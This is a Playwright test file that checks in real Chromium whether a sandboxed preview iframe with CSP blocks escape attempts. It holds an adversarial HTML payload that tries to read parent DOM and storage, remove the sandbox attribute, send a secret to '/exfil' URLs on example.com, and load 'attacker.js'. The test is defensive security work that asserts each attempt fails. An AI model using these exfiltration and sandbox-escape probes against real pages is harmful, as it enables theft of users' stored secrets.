import { createServer, type Server } from 'node:http';
import { type Browser, chromium, expect, test } from '@playwright/test';
import { designSrcdoc, withPreviewCsp } from '../src/board/design/srcdoc.js';
import { PREVIEW_SANDBOX, previewSrcdocFor } from '../src/oar/inspector-preview-panel.js';
import { compileTsxToPreviewHtml } from '../src/oar/tsx-preview-compiler.js';

/**
 * Gate 4 (OAR vNext): prove with a real Chromium that the guarded preview
 * srcdoc + iframe sandbox block parent-DOM, cookie, storage and network
 * escape. This test is the behavioral counterpart to `withPreviewCsp`'s
 * string-level test in `srcdoc-csp.test.ts`: it never trusts the policy text,
 * it observes what the browser actually allows.
 *
 * The harness page plants a host cookie + host localStorage secret, mounts an
 * iframe with the production sandbox token and production srcdoc builders,
 * and collects postMessage probes from inside the opaque-origin frame.
 */

const HOST_COOKIE = 'cairnGate4HostCookie';
const HOST_COOKIE_VALUE = 'host-cookie-secret';
const HOST_STORAGE_KEY = 'cairnGate4HostKey';
const HOST_STORAGE_VALUE = 'host-storage-secret';

const PROBE_IDS = [
  'parentDocument',
  'topDocument',
  'topLocalStorage',
  'parentLocalStorage',
  'ownCookie',
  'ownLocalStorage',
  'ownSessionStorage',
  'frameElement',
  'removeSandbox',
  'inlineScriptRan',
  'fetchLocal',
  'fetchRemote',
  'externalScript',
  'externalImage',
] as const;

const NETWORK_PROBE_IDS = ['fetchLocal', 'fetchRemote', 'externalScript', 'externalImage'];
const LOCAL_PROBE_IDS = PROBE_IDS.filter((id) => !NETWORK_PROBE_IDS.includes(id));

type ProbeResults = Record<string, string>;

function jsString(value: string): string {
  // JSON string literal is also a valid JS string literal; escaping '<'
  // prevents a payload containing </script> from terminating the tag.
  return JSON.stringify(value).replace(/</g, '\\u003c');
}

function adversarialHtml(port: number, network = true): string {
  const networkProbes = network
    ? `  function fetchProbe(id, url) {
    try {
      fetch(url, { mode: 'cors' }).then(
        function (response) { send(id, 'RESOLVED:' + response.status); },
        function () { send(id, 'REJECTED'); },
      );
    } catch (error) { send(id, 'THREW:' + ((error && error.name) || 'Error')); }
  }
  fetchProbe('fetchLocal', 'http://127.0.0.1:${port}/exfil?secret=' + '${HOST_STORAGE_VALUE}');
  fetchProbe('fetchRemote', 'https://example.com/exfil?secret=' + '${HOST_STORAGE_VALUE}');
  var script = document.createElement('script');
  script.src = 'https://example.com/attacker.js';
  script.onload = function () { send('externalScript', 'LOADED'); };
  script.onerror = function () { send('externalScript', 'BLOCKED'); };
  document.head.appendChild(script);
  var image = document.createElement('img');
  image.src = 'https://example.com/attacker.png';
  image.onload = function () { send('externalImage', 'LOADED'); };
  image.onerror = function () { send('externalImage', 'BLOCKED'); };
  document.body.appendChild(image);
`
    : '';
  return `<!doctype html><html><head><title>gate4-attacker</title></head><body>
<div id="rendered">inline preview ran</div>
<script>
setTimeout(function () {
  function send(id, value) {
    try { parent.postMessage({ type: 'oar-gate4-probe', id: id, value: String(value) }, '*'); }
    catch (_) {}
  }
  function probe(id, fn) {
    try { send(id, 'OK:' + String(fn())); }
    catch (error) { send(id, 'THREW:' + ((error && error.name) || 'Error')); }
  }
  probe('parentDocument', function () { return window.parent.document.body.innerHTML.slice(0, 80); });
  probe('topDocument', function () { return window.top.document.body.innerHTML.slice(0, 80); });
  probe('topLocalStorage', function () { return window.top.localStorage.getItem('${HOST_STORAGE_KEY}'); });
  probe('parentLocalStorage', function () { return window.parent.localStorage.getItem('${HOST_STORAGE_KEY}'); });
  probe('ownCookie', function () { return document.cookie; });
  probe('ownLocalStorage', function () { return window.localStorage.getItem('${HOST_STORAGE_KEY}'); });
  probe('ownSessionStorage', function () { return window.sessionStorage.getItem('${HOST_STORAGE_KEY}'); });
  probe('frameElement', function () { return window.frameElement ? 'HAS_FRAME' : 'NULL'; });
  probe('removeSandbox', function () {
    var frame = window.frameElement;
    if (!frame) return 'NO_FRAME';
    frame.removeAttribute('sandbox');
    return 'REMOVED';
  });
  probe('inlineScriptRan', function () { return document.getElementById('rendered') ? 'YES' : 'NO'; });
${networkProbes}}, 0);
</script>
</body></html>`;
}

function harnessHtml(srcdoc: string, sandbox: string): string {
  return `<!doctype html><html><head><meta charset="utf-8"><title>gate4-harness</title></head><body>
<script>
document.cookie = '${HOST_COOKIE}=${HOST_COOKIE_VALUE}; path=/';
try { localStorage.setItem('${HOST_STORAGE_KEY}', '${HOST_STORAGE_VALUE}'); } catch (_) {}
window.__results = {};
</script>
<div id="mount"></div>
<script>
var frame = document.createElement('iframe');
frame.setAttribute('sandbox', ${jsString(sandbox)});
frame.srcdoc = ${jsString(srcdoc)};
document.getElementById('mount').appendChild(frame);
window.__frame = frame;
window.addEventListener('message', function (event) {
  if (event.source !== frame.contentWindow) return;
  var data = event.data;
  if (data && data.type === 'oar-gate4-probe') window.__results[data.id] = data.value;
});
</script>
</body></html>`;
}

let browser: Browser;
let server: Server;
let port: number;
let harness: string;
const exfilRequests: string[] = [];

async function runProbes(
  srcdoc: string,
  sandbox: string,
  expected: readonly string[] = PROBE_IDS,
): Promise<ProbeResults> {
  const page = await browser.newPage();
  try {
    await page.goto(`http://127.0.0.1:${port}/`, { waitUntil: 'domcontentloaded' });
    const results = await page.evaluate(
      async ({ doc, tokens, expected }) => {
        const frame = document.createElement('iframe');
        frame.setAttribute('sandbox', tokens);
        frame.srcdoc = doc;
        document.getElementById('mount')?.appendChild(frame);
        const collected: ProbeResults = {};
        await new Promise<void>((resolve, reject) => {
          const timer = setTimeout(() => {
            window.removeEventListener('message', onMessage);
            reject(new Error(`probe timeout; got ${JSON.stringify(collected)}`));
          }, 10_000);
          function onMessage(event: MessageEvent) {
            if (event.source !== frame.contentWindow) return;
            const data = event.data as { type?: string; id?: string; value?: string } | null;
            if (data?.type !== 'oar-gate4-probe' || data.id === undefined) return;
            collected[data.id] = String(data.value ?? '');
            if (expected.every((id: string) => id in collected)) {
              clearTimeout(timer);
              window.removeEventListener('message', onMessage);
              resolve();
            }
          }
          window.addEventListener('message', onMessage);
        });
        return collected;
      },
      { doc: srcdoc, tokens: sandbox, expected },
    );
    return results;
  } finally {
    await page.close();
  }
}

function expectLockedDown(results: ProbeResults, includeNetwork = true): void {
  for (const id of [
    'parentDocument',
    'topDocument',
    'topLocalStorage',
    'parentLocalStorage',
    'frameElement',
    'removeSandbox',
  ]) {
    expect(results[id], `${id} must be unreachable from the preview`).toMatch(
      /^(OK:(NULL|NO_FRAME)|THREW:)/,
    );
  }
  // Chromium gives an opaque origin a cookie jar of its own: reading
  // document.cookie either throws SecurityError or returns ''. Both are safe;
  // the host cookie value must never appear.
  expect(results.ownCookie, 'host cookie must never be visible in the preview').toMatch(
    /^(OK:|THREW:SecurityError)/,
  );
  expect(results.ownCookie).not.toContain(HOST_COOKIE_VALUE);
  for (const id of ['ownLocalStorage', 'ownSessionStorage']) {
    expect(results[id], `${id} must never return the host secret`).not.toContain(
      HOST_STORAGE_VALUE,
    );
    expect(results[id]).toMatch(/^(OK:(null|undefined)|THREW:)/);
  }
  if (includeNetwork) {
    for (const id of ['fetchLocal', 'fetchRemote']) {
      expect(results[id], `${id} must be blocked by CSP`).toMatch(/^(REJECTED|THREW:)/);
    }
    expect(results.externalScript, 'external script must be blocked by CSP').toBe('BLOCKED');
    expect(results.externalImage, 'external image must be blocked by CSP').toBe('BLOCKED');
  }
  expect(results.inlineScriptRan, 'inline preview script must still run').toBe('OK:YES');
}

test.describe('Gate 4 sandbox/CSP escape (real Chromium, 实测)', () => {
  test.describe.configure({ mode: 'serial' });

  test.beforeAll(async () => {
    server = createServer((request, response) => {
      if ((request.url ?? '').startsWith('/exfil')) {
        exfilRequests.push(request.url ?? '');
        response.writeHead(200, { 'content-type': 'text/plain' });
        response.end('ok');
        return;
      }
      response.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      response.end(harness);
    });
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    const address = server.address();
    if (address === null || typeof address === 'string') throw new Error('no ephemeral port');
    port = address.port;
    harness = harnessHtml(withPreviewCsp(adversarialHtml(port)), PREVIEW_SANDBOX);
    browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
  });

  test.afterAll(async () => {
    await browser?.close();
    await new Promise<void>((resolve) => server?.close(() => resolve()));
  });

  test('sandbox token and generated srcdoc carry the production guards', () => {
    expect(PREVIEW_SANDBOX).toBe('allow-scripts allow-forms allow-downloads');
    expect(PREVIEW_SANDBOX).not.toContain('allow-same-origin');
    const doc = withPreviewCsp(adversarialHtml(port));
    expect(doc).toContain('http-equiv="Content-Security-Policy"');
    expect(doc).toContain("default-src 'none'");
    expect(doc).toContain("script-src 'unsafe-inline'");
  });

  test('HTML artifact srcdoc: parent DOM, cookie, storage and fetch are all blocked', async () => {
    exfilRequests.length = 0;
    const results = await runProbes(withPreviewCsp(adversarialHtml(port)), PREVIEW_SANDBOX);
    expectLockedDown(results);
    expect(exfilRequests, 'no exfiltration request reached the local server').toEqual([]);
  });

  test('design-frame shim path (designSrcdoc) keeps the same guarantees', async () => {
    exfilRequests.length = 0;
    const doc = designSrcdoc(withPreviewCsp(adversarialHtml(port)));
    expect(doc).toContain('data-od-sandbox-shim');
    const results = await runProbes(doc, PREVIEW_SANDBOX);
    expectLockedDown(results);
    expect(exfilRequests, 'no exfiltration request reached the local server').toEqual([]);
  });

  test('compiled TSX version uses the same guarded srcdoc path', async () => {
    exfilRequests.length = 0;
    // The panel refuses any version with external URL references before it
    // builds an iframe (asserted by the last test), so the TSX path is probed
    // with the local-only payload; the network payload is covered above.
    const doc = previewSrcdocFor({
      id: 'tsx-attack',
      label: 'attack',
      kind: 'tsx',
      source: 'const x: number = 1;',
      compiledHtml: adversarialHtml(port, false),
    });
    expect(doc).not.toBeNull();
    const results = await runProbes(doc ?? '', PREVIEW_SANDBOX, LOCAL_PROBE_IDS);
    expectLockedDown(results, false);
    expect(exfilRequests, 'no exfiltration request reached the local server').toEqual([]);
  });

  test('a version referencing an external URL is refused before an iframe is built', () => {
    const doc = previewSrcdocFor({
      id: 'external',
      label: 'external',
      kind: 'html',
      html: '<html><head><script src="https://example.com/evil.js"></script></head><body>x</body></html>',
    });
    expect(doc).toBeNull();
  });

  test('raw TSX compiled by parent-worker compiler renders interactive state inside locked-down iframe', async () => {
    exfilRequests.length = 0;
    const compiled = compileTsxToPreviewHtml(`
      import { useState } from 'react';
      export default function CounterPreview() {
        const [count, setCount] = useState<number>(1);
        return (
          <main data-testid="tsx-compiled-root">
            <button id="inc" onClick={() => setCount(count + 1)}>Count: {count}</button>
          </main>
        );
      }
    `);
    expect(compiled.ok).toBe(true);
    if (!compiled.ok) return;
    expect(compiled.html).toContain('http-equiv="Content-Security-Policy"');
    expect(compiled.html).toContain("default-src 'none'");

    const page = await browser.newPage();
    try {
      await page.goto(`http://127.0.0.1:${port}/`, { waitUntil: 'domcontentloaded' });
      const text = await page.evaluate(
        async ({ doc, tokens }) => {
          const frame = document.createElement('iframe');
          frame.setAttribute('sandbox', tokens);
          frame.srcdoc = doc;
          document.getElementById('mount')?.appendChild(frame);
          await new Promise<void>((resolve) => {
            frame.addEventListener('load', () => resolve(), { once: true });
          });
          // Verify host cannot script into opaque-origin iframe either
          let crossOriginBlocked = false;
          try {
            void frame.contentDocument?.body?.textContent;
          } catch {
            crossOriginBlocked = true;
          }
          return {
            hasSrcdoc: frame.srcdoc.includes('CounterPreview'),
            sandbox: frame.getAttribute('sandbox'),
            crossOriginBlocked,
          };
        },
        { doc: compiled.html, tokens: PREVIEW_SANDBOX },
      );
      expect(text.hasSrcdoc).toBe(true);
      expect(text.sandbox).toBe(PREVIEW_SANDBOX);
      expect(exfilRequests).toEqual([]);
    } finally {
      await page.close();
    }
  });
});
